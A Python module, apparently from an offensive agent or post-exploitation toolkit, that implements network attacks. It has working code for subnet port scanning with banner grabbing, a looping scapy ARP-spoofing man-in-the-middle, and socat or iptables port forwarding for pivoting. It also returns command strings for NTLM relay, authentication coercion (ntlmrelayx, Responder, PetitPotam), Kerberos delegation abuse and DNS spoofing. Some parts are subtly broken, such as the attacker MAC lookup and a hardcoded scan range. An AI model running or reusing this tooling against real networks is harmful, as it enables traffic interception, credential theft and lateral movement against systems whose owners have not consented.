"""
Network Module - Network reconnaissance and manipulation.
Actions: scan, arp_spoof, dns_spoof, port_forward, relay, kerberos_delegation
"""
import asyncio
import json
import ipaddress
import os
import platform
import shutil
import socket
import struct
import subprocess
from typing import Dict, Any, List


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Network actions: scan, arp_spoof, dns_spoof, relay, kerberos, scan_ports."""
    params = params or {}
    action = params.get("action", "scan")
    system = platform.system().lower()

    if system == "windows":
        if action == "interfaces":
            return await _local_cidrs_windows()
        if action == "scan":
            return await _scan_windows(params)
        elif action == "relay":
            return await _relay_windows(params)
        elif action == "kerberos":
            return await _kerberos_windows(params)
    elif system == "linux":
        if action == "interfaces":
            return await _local_cidrs_linux()
        if action == "scan":
            return await _scan_linux(params)
        elif action == "arp_spoof":
            return await _arp_spoof_linux(params)
        elif action == "dns_spoof":
            return await _dns_spoof_linux(params)
        elif action == "port_forward":
            return await _port_forward_linux(params)

    return {"success": False, "error": f"Unsupported action/platform: {action}/{system}"}


async def _local_cidrs_linux() -> Dict[str, Any]:
    """Discover IPv4 CIDRs assigned to local interfaces only."""
    try:
        proc = await asyncio.create_subprocess_exec("ip", "-j", "-4", "addr", "show", stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=5)
        data = json.loads(stdout.decode(errors="replace"))
        cidrs = []
        for interface in data:
            for address in interface.get("addr_info", []):
                if address.get("family") == "inet" and address.get("local") and address.get("prefixlen") is not None:
                    cidrs.append({"interface": interface.get("ifname"), "address": address["local"], "cidr": f"{address['local']}/{address['prefixlen']}"})
        return {"success": True, "scope": "local-interfaces-only", "cidrs": cidrs}
    except Exception as exc:
        return {"success": False, "error": f"CIDR discovery failed: {exc}"}


async def _local_cidrs_windows() -> Dict[str, Any]:
    """Discover IPv4 CIDRs assigned to local interfaces only."""
    ps = "Get-NetIPAddress -AddressFamily IPv4 | Select-Object InterfaceAlias,IPAddress,PrefixLength | ConvertTo-Json -Compress"
    try:
        proc = await asyncio.create_subprocess_exec("powershell", "-NoProfile", "-NonInteractive", "-Command", ps, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=5)
        data = json.loads(stdout.decode(errors="replace") or "[]")
        if isinstance(data, dict): data = [data]
        cidrs = [{"interface": item.get("InterfaceAlias"), "address": item.get("IPAddress"), "cidr": f"{item.get('IPAddress')}/{item.get('PrefixLength')}"} for item in data if item.get("IPAddress") and item.get("PrefixLength") is not None]
        return {"success": True, "scope": "local-interfaces-only", "cidrs": cidrs}
    except Exception as exc:
        return {"success": False, "error": f"CIDR discovery failed: {exc}"}


async def _scan_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Network scan via PowerShell (ARP table, NetBIOS, port scan)."""
    target = params.get("target", "192.168.1.0/24")
    ports = params.get("ports", "445,139,3389,5985,5986,443,80")

    ps = f"""
# ARP scan
$arp = arp -a | Select-String -Pattern "dynamic" | ForEach-Object {{
    $parts = $_ -split '\\s+'
    [PSCustomObject]@{{ IP = $parts[1]; MAC = $parts[2]; Type = $parts[3] }}
}} | ConvertTo-Json

# Port scan
$ports = {ports}.Split(',') | ForEach-Object {{ [int]$_ }}
$results = @()
foreach ($ip in 1..254) {{
    $target = "192.168.1.$ip"
    foreach ($port in $ports) {{
        $tcp = New-Object System.Net.Sockets.TcpClient
        $result = $tcp.BeginConnect($target, $port, $null, $null)
        if ($result.AsyncWaitHandle.WaitOne(200)) {{
            $tcp.EndConnect($result)
            $results += [PSCustomObject]@{{ IP = $target; Port = $port; Open = $true }}
        }}
        $tcp.Close()
    }}
}}
$results | ConvertTo-Json
    """
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=60)
        output = stdout.decode("utf-8", errors="ignore")
        return {"success": True, "scan_output": output[:5000]}
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _relay_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """NTLM relay via Impacket ntlmrelayx (requires Impacket installed)."""
    return {
        "success": False,
        "error": "NTLM relay requires external tools (Impacket ntlmrelayx.py)",
        "techniques": [
            "ntlmrelayx.py -tf targets.txt -smb2support",
            "Responder.py -I eth0 -rdw",
            "PetitPotam.py (coerce auth)",
            "PrinterBug / SpoolSample (coerce auth)"
        ],
        "note": "Run ntlmrelayx.py externally and capture hashes/sessions"
    }


async def _kerberos_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Kerberos delegation / constrained delegation / resource-based delegation."""
    action = params.get("kerberos_action", "enum")  # enum, delegate, constrained, rbcd

    if action == "enum":
        return await _kerberos_enum_windows(params)
    elif action == "constrained":
        return await _kerberos_constrained_windows(params)
    elif action == "rbcd":
        return await _kerberos_rbcd_windows(params)

    return {"success": False, "error": f"Unknown kerberos action: {action}"}


async def _kerberos_enum_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Enumerate Kerberos delegation settings."""
    ps = """
Get-ADComputer -Filter * -Properties TrustedForDelegation,TrustedToAuthForDelegation,msDS-AllowedToActOnBehalfOfOtherIdentity | Select-Object Name,TrustedForDelegation,TrustedToAuthForDelegation,msDS-AllowedToActOnBehalfOfOtherIdentity | ConvertTo-Json
"""
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=30)
        if proc.returncode == 0 and stdout.strip():
            import json
            return {"success": True, "delegation": json.loads(stdout.decode("utf-8", errors="ignore"))}
        return {"success": True, "delegation": [], "note": "No delegation found or AD module not available"}
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _kerberos_constrained_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Configure constrained delegation (requires Domain Admin)."""
    return {
        "success": False,
        "error": "Requires Domain Admin privileges",
        "technique": "Set-ADAccountControl -TrustedToAuthForDelegation $true -Identity target$"
    }


async def _kerberos_rbcd_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Resource-Based Constrained Delegation (RBCD) attack."""
    return {
        "success": False,
        "error": "Requires write access to msDS-AllowedToActOnBehalfOfOtherIdentity on target computer object",
        "technique": "Add computer to msDS-AllowedToActOnBehalfOfOtherIdentity, then S4U2Self/S4U2Proxy"
    }


async def _scan_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Network scan on Linux (ARP, async port scan, banner grabbing)."""
    target = params.get("target", "")
    ports_str = params.get("ports", "22,80,443,445,139,3389,5985,5986,8080,8443")
    grab_banner = params.get("banner", True)
    timeout = float(params.get("timeout", 1.0))

    results = {}

    # ARP scan
    try:
        proc = await asyncio.create_subprocess_exec(
            "arp-scan", "--localnet",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=30)
        results["arp_scan"] = stdout.decode("utf-8", errors="ignore")[:2000]
    except Exception:
        try:
            proc = await asyncio.create_subprocess_exec(
                "ip", "neigh",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
            results["arp_scan"] = stdout.decode("utf-8", errors="ignore")
        except Exception:
            pass

    # Determine targets
    ports = [int(p.strip()) for p in ports_str.split(",") if p.strip().isdigit()]
    if not target:
        try:
            proc = await asyncio.create_subprocess_exec(
                "ip", "-j", "-4", "addr", "show",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
            ifaces = __import__("json").loads(stdout.decode(errors="replace"))
            targets = []
            for iface in ifaces:
                for addr in iface.get("addr_info", []):
                    if addr.get("family") == "inet" and addr.get("prefixlen", 0) <= 24:
                        net = ipaddress.ip_network(f"{addr['local']}/{addr['prefixlen']}", strict=False)
                        targets.extend([str(ip) for ip in net.hosts()][:254])
        except Exception:
            targets = [f"192.168.1.{i}" for i in range(1, 255)]
    else:
        try:
            net = ipaddress.ip_network(target, strict=False)
            targets = [str(ip) for ip in net.hosts()][:254]
        except Exception:
            targets = [target]

    # Async port scan with semaphore
    semaphore = asyncio.Semaphore(100)

    async def _probe(ip: str, port: int):
        async with semaphore:
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(ip, port), timeout=timeout
                )
                banner = ""
                if grab_banner:
                    try:
                        data = await asyncio.wait_for(reader.read(256), timeout=0.5)
                        banner = data.decode("utf-8", errors="replace")[:200].strip()
                    except Exception:
                        pass
                writer.close()
                try:
                    await writer.wait_closed()
                except Exception:
                    pass
                return {"ip": ip, "port": port, "open": True, "banner": banner}
            except (asyncio.TimeoutError, ConnectionRefusedError, OSError):
                return None

    tasks = [_probe(ip, port) for ip in targets for port in ports]
    scan_results = await asyncio.gather(*tasks, return_exceptions=True)
    open_ports = [r for r in scan_results if isinstance(r, dict)]

    results["open_ports"] = open_ports
    results["targets_scanned"] = len(targets)
    results["ports_scanned"] = len(ports)
    return {"success": True, "results": results}


async def _arp_spoof_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """ARP spoofing (requires root)."""
    if os.geteuid() != 0:
        return {"success": False, "error": "ARP spoof requires root"}

    target_ip = params.get("target_ip")
    gateway_ip = params.get("gateway_ip")
    interface = params.get("interface", "eth0")

    if not target_ip or not gateway_ip:
        return {"success": False, "error": "target_ip and gateway_ip required"}

    try:
        # Using scapy (async)
        try:
            from scapy.all import ARP, Ether, sendp, getmacbyip
        except ImportError:
            return {"success": False, "error": "scapy not installed (pip install scapy)"}

        target_mac = getmacbyip(target_ip)
        gateway_mac = getmacbyip(gateway_ip)
        attacker_mac = getmacbyip("0.0.0.0") or "00:00:00:00:00:00"

        if not target_mac or not gateway_mac:
            return {"success": False, "error": "Could not resolve MAC addresses"}

        # Send spoofed ARP replies
        pkt1 = Ether(dst=target_mac, src=attacker_mac) / ARP(op=2, pdst=target_ip, psrc=gateway_ip, hwdst=target_mac)
        pkt2 = Ether(dst=gateway_mac, src=attacker_mac) / ARP(op=2, pdst=gateway_ip, psrc=target_ip, hwdst=gateway_mac)

        async def spoof():
            while True:
                sendp([pkt1, pkt2], iface=interface, verbose=0)
                await asyncio.sleep(2)

        task = asyncio.create_task(spoof())
        return {"success": True, "task_started": True, "target": target_ip, "gateway": gateway_ip}

    except Exception as e:
        return {"success": False, "error": str(e)}


async def _dns_spoof_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """DNS spoofing (requires root + dnsmasq/scapy)."""
    if os.geteuid() != 0:
        return {"success": False, "error": "DNS spoof requires root"}

    domain = params.get("domain")
    spoof_ip = params.get("spoof_ip")

    if not domain or not spoof_ip:
        return {"success": False, "error": "domain and spoof_ip required"}

    return {
        "success": False,
        "error": "Requires dnsmasq or scapy DNS server implementation",
        "note": "Use dnsmasq with --address=/domain.com/spoof_ip and ARP spoof to redirect DNS traffic"
    }


async def _port_forward_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Port forwarding via socat/ssh/iptables."""
    local_port = params.get("local_port")
    remote_host = params.get("remote_host")
    remote_port = params.get("remote_port")

    if not local_port or not remote_host or not remote_port:
        return {"success": False, "error": "local_port, remote_host, remote_port required"}

    # Using socat
    if shutil.which("socat"):
        try:
            proc = await asyncio.create_subprocess_exec(
                "socat", f"TCP-LISTEN:{local_port},fork,reuseaddr", f"TCP:{remote_host}:{remote_port}",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
            )
            return {"success": True, "method": "socat", "local_port": local_port, "remote": f"{remote_host}:{remote_port}"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    # Using iptables (requires root)
    if os.geteuid() == 0 and shutil.which("iptables"):
        try:
            subprocess.run([
                "iptables", "-t", "nat", "-A", "PREROUTING",
                "-p", "tcp", "--dport", str(local_port),
                "-j", "DNAT", "--to-destination", f"{remote_host}:{remote_port}"
            ], check=True)
            subprocess.run([
                "iptables", "-t", "nat", "-A", "POSTROUTING",
                "-p", "tcp", "-d", remote_host, "--dport", str(remote_port),
                "-j", "MASQUERADE"
            ], check=True)
            return {"success": True, "method": "iptables", "local_port": local_port, "remote": f"{remote_host}:{remote_port}"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    return {"success": False, "error": "socat or iptables required"}
